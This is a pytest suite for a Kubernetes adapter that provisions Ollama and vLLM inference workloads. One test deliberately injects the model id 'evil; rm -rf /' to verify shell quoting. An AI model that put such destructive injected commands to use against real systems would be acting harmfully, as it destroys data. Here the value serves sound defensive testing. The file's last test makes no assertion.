"""Tests for the Kubernetes adapter: StatefulSet + Service, not a bare pod.

A Kubernetes deployment used to report RUNNING and then fail every request: the
adapter created a pod with no ports and returned ``k8s://namespace/podname``,
which nothing parses. These pin the contract that replaced it, so reverting any
part of it breaks a test rather than a customer.

The kubernetes client is mocked. Behaviour against a live cluster (self-healing,
a served response through the returned address) is integration territory and not
reachable from CI, which has no cluster.
"""
from unittest.mock import DEFAULT, MagicMock, patch

import pytest

from orchestration import recipes
from providers.k8s import k8s_adapter as k8s_adapter_module
from providers.k8s.k8s_adapter import (
    KubernetesAdapter,
    _engine_port,
    _DEFAULT_CACHE_SIZE,
    _DEFAULT_KEEP_ALIVE,
    _MODEL_VOLUME_NAME,
)


# ---------------------------------------------------------------------------
# Engine port resolution
# ---------------------------------------------------------------------------
def test_explicit_port_wins():
    assert _engine_port({"port": 9999, "engine": "ollama"}) == 9999


def test_known_engines_have_ports():
    assert _engine_port({"engine": "ollama"}) == 11434
    # vLLM is GPU-only, so asking for its port without one is not a question
    # with an answer.
    assert _engine_port({"engine": "vllm", "gpu_allocated": 1}) == 8000


def test_engine_name_is_case_insensitive():
    assert _engine_port({"engine": "Ollama"}) == 11434


def test_unknown_engine_falls_back():
    """8000 is the default recipe's port, asserted as a literal so a change
    to it has to be made deliberately here too."""
    assert _engine_port({"engine": "something-new"}) == 8000
    assert _engine_port({}) == 8000
    assert _engine_port(None) == 8000


# ---------------------------------------------------------------------------
# Fixtures
# ---------------------------------------------------------------------------
@pytest.fixture(autouse=True)
def _model_context_unknown(monkeypatch):
    """No Hugging Face lookup for a max_model_len; the tests about it set their own."""
    async def _fetch(model_id, hf_token=None, *, revision=None):
        return None

    monkeypatch.setattr(
        "orchestration.models.model_deployment.preflight.fetch_native_max_len", _fetch,
    )


@pytest.fixture(autouse=True)
def _custom_commands_on(monkeypatch):
    """Most tests here send a command; the ones about the switch turn it off."""
    monkeypatch.setenv("K8S_ALLOW_CUSTOM_COMMANDS", "true")


def _adapter():
    """An adapter with both API clients mocked and no kubeconfig loaded."""
    with patch("providers.k8s.k8s_adapter.config"):
        a = KubernetesAdapter()
    a.core = MagicMock()
    a.core.create_namespaced_service.return_value.metadata.uid = "service-uid"
    a.apps = MagicMock()
    a.policy = MagicMock()
    a.custom = MagicMock()
    return a


def _service(svc_type="ClusterIP", port=11434, node_port=None):
    svc = MagicMock()
    svc.spec.type = svc_type
    p = MagicMock()
    p.port = port
    p.node_port = node_port
    svc.spec.ports = [p]
    return svc


def _metadata(**over):
    md = {
        "namespace": "default",
        "api_key": "dep_test_token",
        "image": "ollama/ollama:latest",
        "cmd": ["ollama", "serve"],
        "engine": "ollama",
        "vcpu_allocated": 2,
        "ram_gb_allocated": 4,
        "gpu_allocated": 1,
    }
    md.update(over)
    return md


def _workload_of(a):
    """The StatefulSet the adapter just created."""
    return a.apps.create_namespaced_stateful_set.call_args.kwargs["body"]


def _container_of(a):
    return _workload_of(a).spec.template.spec.containers[0]


def _env_of(a):
    """Resolve the model's required environment only through its own Secret."""
    secret = a.core.create_namespaced_secret.call_args.kwargs["body"]
    values = {}
    for entry in _container_of(a).env:
        assert entry.value is None
        ref = entry.value_from.secret_key_ref
        assert not ref.optional and ref.name == secret.metadata.name
        values[entry.name] = secret.string_data[ref.key]
    return values


def _scaled_object_of(a):
    """The ScaledObject the adapter just created, or None."""
    call = a.custom.create_namespaced_custom_object.call_args
    return call.kwargs["body"] if call else None


def _claims_of(a):
    """The claim templates on that StatefulSet, or None when it has none."""
    return _workload_of(a).spec.volume_claim_templates


# ---------------------------------------------------------------------------
# provision_node
# ---------------------------------------------------------------------------
@pytest.mark.asyncio
async def test_provision_creates_a_statefulset_and_service(monkeypatch):
    monkeypatch.delenv("K8S_SERVICE_TYPE", raising=False)
    a = _adapter()
    a.core.read_namespaced_service.return_value = _service()

    spec = await a.provision_node(
        provider_resource_id="node-1", pool_id="p1", metadata=_metadata(),
    )

    assert a.apps.create_namespaced_stateful_set.called, \
        "must create a StatefulSet"
    assert not a.apps.create_namespaced_deployment.called, \
        "a Deployment cannot give each replica its own volume"
    assert a.core.create_namespaced_service.called, "must create a Service"
    assert not a.core.create_namespaced_pod.called, "must not create a bare pod"
    assert spec["provider_instance_id"].startswith("inferia-worker-")


@pytest.mark.asyncio
async def test_provisioned_workload_has_port_and_probes(monkeypatch):
    monkeypatch.delenv("K8S_SERVICE_TYPE", raising=False)
    a = _adapter()
    a.core.read_namespaced_service.return_value = _service()

    await a.provision_node(
        provider_resource_id="node-1", pool_id="p1", metadata=_metadata(),
    )

    body = a.apps.create_namespaced_stateful_set.call_args.kwargs["body"]
    container = body.spec.template.spec.containers[0]

    assert container.ports, "a container with no ports cannot be reached"
    assert container.ports[0].container_port == 11434
    assert container.readiness_probe is not None, "readiness gates the Service"
    assert container.liveness_probe is not None, "liveness is what restarts it"
    assert body.spec.replicas == 1


@pytest.mark.asyncio
async def test_cmd_becomes_args_so_the_entrypoint_survives(monkeypatch):
    """Kubernetes ``command`` REPLACES the image entrypoint. ollama/ollama is
    ENTRYPOINT /bin/ollama + CMD ["serve"], so putting ["serve"] in command
    execs a binary named "serve" and crash-loops. Live-reproduced before this
    mapping was fixed."""
    monkeypatch.delenv("K8S_SERVICE_TYPE", raising=False)
    a = _adapter()
    a.core.read_namespaced_service.return_value = _service()

    await a.provision_node(
        provider_resource_id="node-1", pool_id="p1",
        metadata=_metadata(cmd=["serve"]),
    )

    container = a.apps.create_namespaced_stateful_set \
        .call_args.kwargs["body"].spec.template.spec.containers[0]

    assert container.args == ["serve"]
    assert container.command is None, \
        "setting command would discard the image entrypoint"


@pytest.mark.asyncio
async def test_explicit_command_overrides_the_entrypoint(monkeypatch):
    monkeypatch.delenv("K8S_SERVICE_TYPE", raising=False)
    a = _adapter()
    a.core.read_namespaced_service.return_value = _service()

    await a.provision_node(
        provider_resource_id="node-1", pool_id="p1",
        metadata=_metadata(command=["/bin/sh", "-c", "true"], cmd=None),
    )

    container = a.apps.create_namespaced_stateful_set \
        .call_args.kwargs["body"].spec.template.spec.containers[0]

    assert container.command == ["/bin/sh", "-c", "true"]


@pytest.mark.asyncio
async def test_no_cmd_leaves_the_image_to_run_as_built(monkeypatch):
    """The old default was ["sleep", "3600"], which as args to an engine image
    is nonsense. Omitting both is the correct default."""
    monkeypatch.delenv("K8S_SERVICE_TYPE", raising=False)
    a = _adapter()
    a.core.read_namespaced_service.return_value = _service()

    md = _metadata()
    md.pop("cmd")
    await a.provision_node(
        provider_resource_id="node-1", pool_id="p1", metadata=md,
    )

    container = a.apps.create_namespaced_stateful_set \
        .call_args.kwargs["body"].spec.template.spec.containers[0]

    assert container.command is None
    assert container.args is None


@pytest.mark.asyncio
async def test_workload_and_service_share_a_selector(monkeypatch):
    """A Service whose selector misses the pods routes to nothing."""
    monkeypatch.delenv("K8S_SERVICE_TYPE", raising=False)
    a = _adapter()
    a.core.read_namespaced_service.return_value = _service()

    await a.provision_node(
        provider_resource_id="node-1", pool_id="p1", metadata=_metadata(),
    )

    dep = a.apps.create_namespaced_stateful_set.call_args.kwargs["body"]
    svc = a.core.create_namespaced_service.call_args.kwargs["body"]

    assert dep.spec.selector.match_labels == svc.spec.selector
    assert dep.spec.template.metadata.labels["inferia-instance"] == \
        svc.spec.selector["inferia-instance"]


@pytest.mark.asyncio
async def test_service_type_defaults_to_cluster_ip(monkeypatch):
    # A default is only a default with nothing set; local dev exports this.
    monkeypatch.delenv("K8S_SERVICE_TYPE", raising=False)
    a = _adapter()
    a.core.read_namespaced_service.return_value = _service()

    await a.provision_node(
        provider_resource_id="node-1", pool_id="p1", metadata=_metadata(),
    )

    svc = a.core.create_namespaced_service.call_args.kwargs["body"]
    assert svc.spec.type == "ClusterIP"


@pytest.mark.asyncio
async def test_service_type_from_env(monkeypatch):
    monkeypatch.setenv("K8S_SERVICE_TYPE", "NodePort")
    a = _adapter()
    a.core.read_namespaced_service.return_value = _service(
        svc_type="NodePort", node_port=30001,
    )
    monkeypatch.setenv("K8S_NODEPORT_HOST", "gpu-control-plane")
    spec = await a.provision_node(
        provider_resource_id="node-1", pool_id="p1",
        metadata=_metadata(nodeport_host="untrusted.example"),
    )
    assert spec["expose_url"] == "http://gpu-control-plane:30001"
    a.core.list_node.assert_not_called()

    svc = a.core.create_namespaced_service.call_args.kwargs["body"]
    assert svc.spec.type == "NodePort"


@pytest.mark.asyncio
async def test_a_deployment_can_not_choose_its_service_type(monkeypatch):
    """A per-deployment LoadBalancer would put an unauthenticated engine on
    the internet; the type is the operator's K8S_SERVICE_TYPE."""
    monkeypatch.setenv("K8S_SERVICE_TYPE", "NodePort")
    a = _adapter()
    with pytest.raises(ValueError, match="service type 'LoadBalancer' is not allowed"):
        await a.provision_node(provider_resource_id="node-1", pool_id="p1",
                               metadata=_metadata(service_type="LoadBalancer"))
    a.core.create_namespaced_service.assert_not_called()
    a.apps.create_namespaced_stateful_set.assert_not_called()


@pytest.mark.asyncio
async def test_a_service_type_matching_the_operators_is_fine(monkeypatch):
    monkeypatch.setenv("K8S_SERVICE_TYPE", "ClusterIP")
    a = _adapter()
    a.core.read_namespaced_service.return_value = _service()
    await a.provision_node(provider_resource_id="node-1", pool_id="p1",
                           metadata=_metadata(service_type="ClusterIP"))
    assert a.core.create_namespaced_service.call_args.kwargs["body"].spec.type == "ClusterIP"


@pytest.mark.asyncio
async def test_failed_workload_rolls_back_the_service(monkeypatch):
    """The Service is created first, so it is what gets stranded."""
    monkeypatch.delenv("K8S_SERVICE_TYPE", raising=False)
    a = _adapter()
    a.apps.create_namespaced_stateful_set.side_effect = RuntimeError("boom")

    with pytest.raises(RuntimeError):
        await a.provision_node(
            provider_resource_id="node-1", pool_id="p1", metadata=_metadata(),
        )

    assert a.core.delete_namespaced_service.called, \
        "a Service with nothing behind it routes to nothing"


# ---------------------------------------------------------------------------
# Endpoint resolution
# ---------------------------------------------------------------------------
@pytest.mark.asyncio
async def test_cluster_ip_resolves_to_cluster_dns():
    a = _adapter()
    a.core.read_namespaced_service.return_value = _service(port=11434)

    url = await a._resolve_url("dep-1", "default")

    assert url == "http://dep-1.default.svc.cluster.local:11434"


@pytest.mark.asyncio
async def test_node_port_survives_node_address_changes(monkeypatch):
    from inference.core.validators import validate_upstream_url

    monkeypatch.setenv("K8S_NODEPORT_HOST", "Gpus.Site.Example")
    a = _adapter()
    a.core.read_namespaced_service.return_value = _service(
        svc_type="NodePort", node_port=31234,
    )
    a.core.list_node.side_effect = AssertionError("NodePort must not discover IPs")
    first = await a._resolve_url("dep-1", "default")
    a.apps.read_namespaced_stateful_set.return_value.status.ready_replicas = 1
    ready = await a.wait_for_ready(provider_instance_id="dep-1")
    assert first == ready == "http://gpus.site.example:31234"
    assert validate_upstream_url(ready, []) == ready
    a.core.list_node.assert_not_called()


@pytest.mark.asyncio
@pytest.mark.parametrize("host", [
    "", "10.0.0.7", "127.1", "[::1]", "0x7f000001", "localhost", "a.localhost",
    "http://example.net", "name.example:30000", "invalid..domain", "example.net/path",
    "user@host", "host?x", "example.net#fragment", "a" * 64, "host\n",
])
async def test_node_port_rejects_unstable_or_invalid_hosts_before_creation(monkeypatch, host):
    monkeypatch.setenv("K8S_SERVICE_TYPE", "NodePort")
    monkeypatch.setenv("K8S_NODEPORT_HOST", host)
    a = _adapter()
    with pytest.raises(ValueError, match="K8S_NODEPORT_HOST"):
        await a.provision_node(
            provider_resource_id="node", pool_id="p1",
            metadata=_metadata(nodeport_host="ignored.example"),
        )
    a.core.create_namespaced_service.assert_not_called()
    a.apps.create_namespaced_stateful_set.assert_not_called()


@pytest.mark.asyncio
@pytest.mark.parametrize("port", [None, 0, 65536])
async def test_node_port_requires_an_allocated_port(monkeypatch, port):
    monkeypatch.setenv("K8S_NODEPORT_HOST", "gpu-control-plane")
    a = _adapter()
    a.core.read_namespaced_service.return_value = _service(
        svc_type="NodePort", node_port=port,
    )
    with pytest.raises(RuntimeError, match="no valid NodePort"):
        await a._resolve_url("dep-1", "default")


# ---------------------------------------------------------------------------
# wait_for_ready
# ---------------------------------------------------------------------------
@pytest.mark.asyncio
async def test_wait_for_ready_returns_a_real_address():
    """The regression that motivated all of this: the old adapter returned
    k8s://namespace/podname, which nothing in the codebase parses."""
    a = _adapter()
    dep = MagicMock()
    dep.status.ready_replicas = 1
    a.apps.read_namespaced_stateful_set.return_value = dep
    a.core.read_namespaced_service.return_value = _service(port=11434)

    url = await a.wait_for_ready(provider_instance_id="dep-1", timeout=5)

    assert url.startswith("http://"), "the router can only use an http address"
    assert "k8s://" not in url


@pytest.mark.asyncio
async def test_wait_for_ready_times_out_without_a_ready_replica():
    a = _adapter()
    dep = MagicMock()
    dep.status.ready_replicas = 0
    a.apps.read_namespaced_stateful_set.return_value = dep

    with pytest.raises(RuntimeError, match="no ready replica"):
        await a.wait_for_ready(provider_instance_id="dep-1", timeout=0)


@pytest.mark.asyncio
async def test_wait_for_ready_ignores_scheduled_but_unready_replicas():
    """A scheduled pod is not a serving one. Readiness must come from the
    probe, not from the pod existing."""
    a = _adapter()
    dep = MagicMock()
    dep.status.ready_replicas = None  # replicas exist, none ready
    a.apps.read_namespaced_stateful_set.return_value = dep

    with pytest.raises(RuntimeError):
        await a.wait_for_ready(provider_instance_id="dep-1", timeout=0)


def _pod_waiting(reason, message=""):
    """A pod list whose only container is waiting for the given reason."""
    pod = MagicMock()
    pod.status.container_statuses[0].state.waiting.reason = reason
    pod.status.container_statuses[0].state.waiting.message = message
    pods = MagicMock()
    pods.items = [pod]
    return pods


def _fast_clock(monkeypatch, seconds_per_poll):
    """Advance time by a fixed step per poll, and do not really sleep."""
    import asyncio

    ticks = [0.0]

    def _now():
        return ticks[0]

    async def _sleep(_):
        ticks[0] += seconds_per_poll

    monkeypatch.setattr(k8s_adapter_module.time, "time", _now)
    monkeypatch.setattr(asyncio, "sleep", _sleep)
    return ticks


@pytest.mark.asyncio
async def test_pulling_an_image_does_not_spend_the_readiness_budget(monkeypatch):
    """The vLLM image is tens of GB. Charging the pull to the readiness budget
    failed a deployment that was working: live-reproduced on a GPU node, where
    the pod was killed mid-pull and the deployment marked FAILED."""
    a = _adapter()
    sts = MagicMock()
    sts.status.ready_replicas = 0
    a.apps.read_namespaced_stateful_set.return_value = sts
    a.core.list_namespaced_pod.return_value = _pod_waiting("ContainerCreating")
    a.core.read_namespaced_service.return_value = _service(port=8000)
    _fast_clock(monkeypatch, seconds_per_poll=400)

    polls = []

    def _ready_after_four(**_):
        polls.append(1)
        if len(polls) > 4:
            sts.status.ready_replicas = 1
            a.core.list_namespaced_pod.return_value = MagicMock(items=[])
        return sts

    a.apps.read_namespaced_stateful_set.side_effect = _ready_after_four

    url = await a.wait_for_ready(provider_instance_id="dep-1", timeout=900)

    assert url.startswith("http://"), "1600s of pulling must not fail a 900s wait"


@pytest.mark.asyncio
async def test_an_image_that_cannot_be_pulled_fails_at_once(monkeypatch):
    """Waiting out the budget turns a typo in a tag into a 15-minute wait."""
    a = _adapter()
    sts = MagicMock()
    sts.status.ready_replicas = 0
    a.apps.read_namespaced_stateful_set.return_value = sts
    a.core.list_namespaced_pod.return_value = _pod_waiting(
        "ImagePullBackOff", "Back-off pulling image",
    )
    ticks = _fast_clock(monkeypatch, seconds_per_poll=300)

    with pytest.raises(RuntimeError, match="cannot pull its image"):
        await a.wait_for_ready(provider_instance_id="dep-1", timeout=900)

    assert ticks[0] == 0, "it must not wait before reporting a failed pull"


@pytest.mark.asyncio
async def test_a_pull_that_never_finishes_still_gives_up(monkeypatch):
    a = _adapter()
    sts = MagicMock()
    sts.status.ready_replicas = 0
    a.apps.read_namespaced_stateful_set.return_value = sts
    a.core.list_namespaced_pod.return_value = _pod_waiting("ContainerCreating")
    _fast_clock(monkeypatch, seconds_per_poll=600)

    with pytest.raises(RuntimeError, match="had not started its container"):
        await a.wait_for_ready(provider_instance_id="dep-1", timeout=900)



def _pod_crashing(exit_code, message):
    """A pod whose container exited and is waiting to be restarted."""
    pods = _pod_waiting("CrashLoopBackOff", "back-off 10s restarting failed container")
    status = pods.items[0].status.container_statuses[0]
    status.last_state.terminated.exit_code = exit_code
    status.last_state.terminated.message = message
    return pods


@pytest.mark.asyncio
async def test_a_container_that_keeps_exiting_fails_at_once(monkeypatch):
    """A failed `ollama pull` exits in a second; it must not cost 15 minutes."""
    a = _adapter()
    sts = MagicMock()
    sts.status.ready_replicas = 0
    a.apps.read_namespaced_stateful_set.return_value = sts
    a.core.list_namespaced_pod.return_value = _pod_crashing(
        1, "pulling manifest\nError: pull model manifest: file does not exist\n",
    )
    ticks = _fast_clock(monkeypatch, seconds_per_poll=300)

    with pytest.raises(RuntimeError, match="keeps exiting on start") as exc:
        await a.wait_for_ready(provider_instance_id="dep-1", timeout=900)

    assert ticks[0] == 0, "it must not wait before reporting a crash"
    assert "exit code 1: Error: pull model manifest: file does not exist" in str(exc.value)


@pytest.mark.asyncio
async def test_a_crash_with_no_logs_still_reports_its_exit_code(monkeypatch):
    a = _adapter()
    sts = MagicMock()
    sts.status.ready_replicas = 0
    a.apps.read_namespaced_stateful_set.return_value = sts
    a.core.list_namespaced_pod.return_value = _pod_crashing(137, None)
    _fast_clock(monkeypatch, seconds_per_poll=300)

    with pytest.raises(RuntimeError, match=r"keeps exiting on start: exit code 137$"):
        await a.wait_for_ready(provider_instance_id="dep-1", timeout=900)


@pytest.mark.asyncio
async def test_a_running_container_is_not_mistaken_for_a_crash(monkeypatch):
    """Loading a model shows no waiting reason; only the budget ends it."""
    a = _adapter()
    sts = MagicMock()
    sts.status.ready_replicas = 0
    a.apps.read_namespaced_stateful_set.return_value = sts
    a.core.list_namespaced_pod.return_value = _pod_waiting(None)
    _fast_clock(monkeypatch, seconds_per_poll=600)

    with pytest.raises(RuntimeError, match="had no ready replica"):
        await a.wait_for_ready(provider_instance_id="dep-1", timeout=900)


# ---------------------------------------------------------------------------
# deprovision_node
# ---------------------------------------------------------------------------
@pytest.mark.asyncio
async def test_deprovision_removes_the_workload_and_its_service():
    a = _adapter()

    await a.deprovision_node(provider_instance_id="dep-1")

    assert a.apps.delete_namespaced_stateful_set.called
    assert a.core.delete_namespaced_service.called, \
        "a leftover Service points at nothing"


@pytest.mark.asyncio
async def test_deprovision_tolerates_a_missing_workload():
    """Deprovision runs on rollback paths too, where one object may be gone."""
    from kubernetes import client as k8s_client

    a = _adapter()
    a.apps.delete_namespaced_stateful_set.side_effect = \
        k8s_client.exceptions.ApiException(status=404)

    await a.deprovision_node(provider_instance_id="dep-1")

    assert a.core.delete_namespaced_service.called, \
        "the Service must still be removed when the workload is already gone"


@pytest.mark.asyncio
async def test_deprovision_reraises_a_real_api_error():
    from kubernetes import client as k8s_client

    a = _adapter()
    a.apps.delete_namespaced_stateful_set.side_effect = \
        k8s_client.exceptions.ApiException(status=403)

    with pytest.raises(k8s_client.exceptions.ApiException):
        await a.deprovision_node(provider_instance_id="dep-1")


# ---------------------------------------------------------------------------
# get_logs
# ---------------------------------------------------------------------------
@pytest.mark.asyncio
async def test_get_logs_resolves_the_pod_by_label():
    """provider_instance_id names the workload, not a pod, and there may be
    more than one pod behind it."""
    a = _adapter()
    pod = MagicMock()
    pod.metadata.name = "dep-1-5d4f7c9b8d-abcde"
    listing = MagicMock()
    listing.items = [pod]
    a.core.list_namespaced_pod.return_value = listing
    a.core.read_namespaced_pod_log.return_value = "line one\nline two"

    out = await a.get_logs(provider_instance_id="dep-1")

    assert out["logs"] == ["line one", "line two"]
    assert a.core.read_namespaced_pod_log.call_args.kwargs["name"] == \
        "dep-1-5d4f7c9b8d-abcde"
    selector = a.core.list_namespaced_pod.call_args.kwargs["label_selector"]
    assert selector == "inferia-instance=dep-1"


@pytest.mark.asyncio
async def test_get_logs_when_no_pod_exists_yet():
    a = _adapter()
    listing = MagicMock()
    listing.items = []
    a.core.list_namespaced_pod.return_value = listing

    out = await a.get_logs(provider_instance_id="dep-1")

    assert "No pod yet" in out["logs"][0]


# ---------------------------------------------------------------------------
# Capabilities
# ---------------------------------------------------------------------------
def test_readiness_timeout_allows_for_an_image_pull():
    """ollama/ollama is 9.18GB. The old 120s budget could not cover a first
    pull, so the deploy failed and the pod was torn down mid-download."""
    caps = KubernetesAdapter.CAPABILITIES
    assert caps.readiness_timeout_seconds >= 600


# ---------------------------------------------------------------------------
# Model loading
# ---------------------------------------------------------------------------
@pytest.mark.asyncio
async def test_ollama_pulls_the_model_on_start(monkeypatch):
    monkeypatch.delenv("K8S_SERVICE_TYPE", raising=False)
    a = _adapter()
    a.core.read_namespaced_service.return_value = _service()

    await a.provision_node(
        provider_resource_id="node-1", pool_id="p1",
        metadata=_metadata(model_id="qwen2:0.5b"),
    )

    container = _container_of(a)
    script = " ".join(container.args or [])

    assert "ollama pull" in script, "the model is never fetched otherwise"
    assert "qwen2:0.5b" in script
    assert container.command == ["/bin/sh", "-c"], \
        "a pull needs a shell; the entrypoint cannot run one"


@pytest.mark.asyncio
async def test_a_failed_ollama_pull_stops_the_container(monkeypatch):
    """Without the exit, the server idles with no model until the startup
    probe gives up 15 minutes later."""
    monkeypatch.delenv("K8S_SERVICE_TYPE", raising=False)
    a = _adapter()
    a.core.read_namespaced_service.return_value = _service()

    await a.provision_node(
        provider_resource_id="node-1", pool_id="p1",
        metadata=_metadata(model_id="qwen2:0.5b"),
    )

    script = " ".join(_container_of(a).args or [])
    assert "ollama pull qwen2:0.5b || exit 1;" in script


@pytest.mark.asyncio
async def test_a_crash_keeps_its_logs_as_the_exit_message(monkeypatch):
    monkeypatch.delenv("K8S_SERVICE_TYPE", raising=False)
    a = _adapter()
    a.core.read_namespaced_service.return_value = _service()

    await a.provision_node(
        provider_resource_id="node-1", pool_id="p1",
        metadata=_metadata(model_id="qwen2:0.5b"),
    )

    assert _container_of(a).termination_message_policy == "FallbackToLogsOnError"


@pytest.mark.asyncio
async def test_ollama_model_name_is_shell_quoted(monkeypatch):
    """The model id comes from user input and lands in a shell command."""
    monkeypatch.delenv("K8S_SERVICE_TYPE", raising=False)
    a = _adapter()
    a.core.read_namespaced_service.return_value = _service()

    await a.provision_node(
        provider_resource_id="node-1", pool_id="p1",
        metadata=_metadata(model_id="evil; rm -rf /"),
    )

    script = " ".join(_container_of(a).args or [])

    assert "; rm -rf /" not in script.replace("'evil; rm -rf /'", ""), \
        "an unquoted model id is command injection"
    assert "'evil; rm -rf /'" in script


@pytest.mark.asyncio
async def test_ollama_startup_probe_checks_the_model(monkeypatch):
    """Ollama opens its port before the model exists, so a port check would
    pass with nothing served. Kubernetes runs no other probe until this one
    passes, which is why the slow check belongs here."""
    monkeypatch.delenv("K8S_SERVICE_TYPE", raising=False)
    a = _adapter()
    a.core.read_namespaced_service.return_value = _service()

    await a.provision_node(
        provider_resource_id="node-1", pool_id="p1",
        metadata=_metadata(model_id="qwen2:0.5b"),
    )

    probe = _container_of(a).startup_probe

    assert probe._exec is not None
    assert "ollama show" in " ".join(probe._exec.command)
    assert probe.failure_threshold * probe.period_seconds >= 600, \
        "a first model pull takes minutes"


@pytest.mark.asyncio
async def test_readiness_does_not_check_the_model(monkeypatch):
    """The regression this split exists for. Asking a busy engine whether it
    can serve gets no answer in time, so the replica the autoscaler just added
    is removed from the Service for being under load."""
    monkeypatch.delenv("K8S_SERVICE_TYPE", raising=False)
    a = _adapter()
    a.core.read_namespaced_service.return_value = _service()

    await a.provision_node(
        provider_resource_id="node-1", pool_id="p1",
        metadata=_metadata(model_id="qwen2:0.5b"),
    )

    probe = _container_of(a).readiness_probe

    assert probe._exec is None, "readiness must not run a command in the container"
    assert probe.http_get is not None
    assert probe.http_get.path == "/api/version", \
        "measured at 2-5ms under load, against 63-109ms for a model check"


@pytest.mark.asyncio
async def test_every_probe_sets_its_own_timeout(monkeypatch):
    """Kubernetes defaults timeoutSeconds to 1. That is what the exec probe
    could not meet on a loaded node."""
    monkeypatch.delenv("K8S_SERVICE_TYPE", raising=False)
    a = _adapter()
    a.core.read_namespaced_service.return_value = _service()

    await a.provision_node(
        provider_resource_id="node-1", pool_id="p1",
        metadata=_metadata(model_id="qwen2:0.5b"),
    )

    container = _container_of(a)

    for name in ("startup_probe", "readiness_probe", "liveness_probe"):
        probe = getattr(container, name)
        assert probe.timeout_seconds and probe.timeout_seconds > 1, name


@pytest.mark.asyncio
async def test_liveness_is_slower_to_act_than_readiness(monkeypatch):
    """Readiness removes a pod from the Service; liveness restarts it, which
    costs a full model load. They should not react at the same rate."""
    monkeypatch.delenv("K8S_SERVICE_TYPE", raising=False)
    a = _adapter()
    a.core.read_namespaced_service.return_value = _service()

    await a.provision_node(
        provider_resource_id="node-1", pool_id="p1",
        metadata=_metadata(model_id="qwen2:0.5b"),
    )

    container = _container_of(a)
    ready = container.readiness_probe
    live = container.liveness_probe

    ready_budget = ready.period_seconds * ready.failure_threshold
    live_budget = live.period_seconds * live.failure_threshold
    assert live_budget > ready_budget


@pytest.mark.asyncio
async def test_non_ollama_engine_keeps_the_tcp_probe(monkeypatch):
    """vLLM takes the model as a start argument and loads it itself."""
    monkeypatch.delenv("K8S_SERVICE_TYPE", raising=False)
    a = _adapter()
    a.core.read_namespaced_service.return_value = _service(port=8000)

    await a.provision_node(
        provider_resource_id="node-1", pool_id="p1",
        metadata=_metadata(engine="vllm", cmd=["--model", "x"]),
    )

    container = _container_of(a)

    assert container.readiness_probe.tcp_socket is not None
    assert container.args == ["--model", "x"]


# ---------------------------------------------------------------------------
# Model persistence
# ---------------------------------------------------------------------------
@pytest.mark.asyncio
async def test_each_replica_gets_its_own_volume(monkeypatch):
    """A shared ReadWriteOnce volume binds to one node and blocks every
    replica placed anywhere else."""
    monkeypatch.delenv("K8S_SERVICE_TYPE", raising=False)
    a = _adapter()
    a.core.read_namespaced_service.return_value = _service()

    await a.provision_node(
        provider_resource_id="node-1", pool_id="p1", metadata=_metadata(),
    )

    claims = _claims_of(a)
    assert claims, "without a claim every replaced pod re-downloads the model"
    assert len(claims) == 1
    assert claims[0].metadata.name == _MODEL_VOLUME_NAME
    assert claims[0].spec.resources.requests["storage"] == _DEFAULT_CACHE_SIZE
    assert claims[0].spec.access_modes == ["ReadWriteOnce"]

    assert not a.core.create_namespaced_persistent_volume_claim.called, \
        "Kubernetes creates one claim per replica from the template"

    mount = _container_of(a).volume_mounts[0]
    assert mount.name == _MODEL_VOLUME_NAME, \
        "the mount name must match the template or nothing is mounted"
    assert mount.mount_path == "/root/.ollama", \
        "mounting anywhere else caches nothing"


@pytest.mark.asyncio
async def test_cache_size_is_overridable(monkeypatch):
    """A 70B model does not fit the default."""
    monkeypatch.delenv("K8S_SERVICE_TYPE", raising=False)
    a = _adapter()
    a.core.read_namespaced_service.return_value = _service()

    await a.provision_node(
        provider_resource_id="node-1", pool_id="p1",
        metadata=_metadata(model_cache_size="200Gi"),
    )

    assert _claims_of(a)[0].spec.resources.requests["storage"] == "200Gi"


@pytest.mark.asyncio
async def test_engine_with_no_known_model_dir_gets_no_volume(monkeypatch):
    monkeypatch.delenv("K8S_SERVICE_TYPE", raising=False)
    a = _adapter()
    a.core.read_namespaced_service.return_value = _service()

    await a.provision_node(
        provider_resource_id="node-1", pool_id="p1",
        metadata=_metadata(engine="something-new"),
    )

    assert _claims_of(a) is None
    assert _container_of(a).volume_mounts is None


@pytest.mark.asyncio
async def test_deprovision_removes_every_replica_volume():
    """Claims outlive the StatefulSet by design, and their names carry a
    replica ordinal, so they go by label."""
    a = _adapter()

    await a.deprovision_node(provider_instance_id="dep-1")

    call = a.core.delete_collection_namespaced_persistent_volume_claim.call_args
    assert call is not None, "claims left behind leak their storage"
    assert call.kwargs["label_selector"] == "inferia-instance=dep-1"


@pytest.mark.asyncio
async def test_ollama_without_a_model_id_is_left_alone(monkeypatch):
    """Nothing to pull, so the startup override does not apply. The volume
    still does, since the engine writes weights there either way."""
    monkeypatch.delenv("K8S_SERVICE_TYPE", raising=False)
    a = _adapter()
    a.core.read_namespaced_service.return_value = _service()

    await a.provision_node(
        provider_resource_id="node-1", pool_id="p1", metadata=_metadata(),
    )

    container = _container_of(a)

    assert container.startup_probe._exec is None, \
        "nothing to check for: no model was named"
    assert container.readiness_probe.http_get.path == "/api/version"
    assert _claims_of(a), "the engine writes weights there either way"


@pytest.mark.asyncio
async def test_ollama_model_stays_resident(monkeypatch):
    """Ollama unloads 5 minutes after the last request, so the next one waits
    for a reload: 14.9s cold against 0.34s resident on a deployed qwen2:0.5b."""
    monkeypatch.delenv("K8S_SERVICE_TYPE", raising=False)
    a = _adapter()
    a.core.read_namespaced_service.return_value = _service()

    await a.provision_node(
        provider_resource_id="node-1", pool_id="p1",
        metadata=_metadata(model_id="qwen2:0.5b"),
    )

    env = _env_of(a)

    assert env.get("OLLAMA_KEEP_ALIVE") == _DEFAULT_KEEP_ALIVE
    assert _DEFAULT_KEEP_ALIVE == "-1", "anything else still unloads"


@pytest.mark.asyncio
async def test_keep_alive_is_overridable(monkeypatch):
    """A node hosting many models may want them evicted."""
    monkeypatch.delenv("K8S_SERVICE_TYPE", raising=False)
    a = _adapter()
    a.core.read_namespaced_service.return_value = _service()

    await a.provision_node(
        provider_resource_id="node-1", pool_id="p1",
        metadata=_metadata(model_id="qwen2:0.5b", keep_alive="10m"),
    )

    env = _env_of(a)

    assert env.get("OLLAMA_KEEP_ALIVE") == "10m"


@pytest.mark.asyncio
async def test_non_ollama_engine_gets_no_keep_alive(monkeypatch):
    monkeypatch.delenv("K8S_SERVICE_TYPE", raising=False)
    a = _adapter()
    a.core.read_namespaced_service.return_value = _service(port=8000)

    await a.provision_node(
        provider_resource_id="node-1", pool_id="p1",
        metadata=_metadata(engine="vllm", cmd=["--model", "x"]),
    )

    env = {e.name for e in (_container_of(a).env or [])}

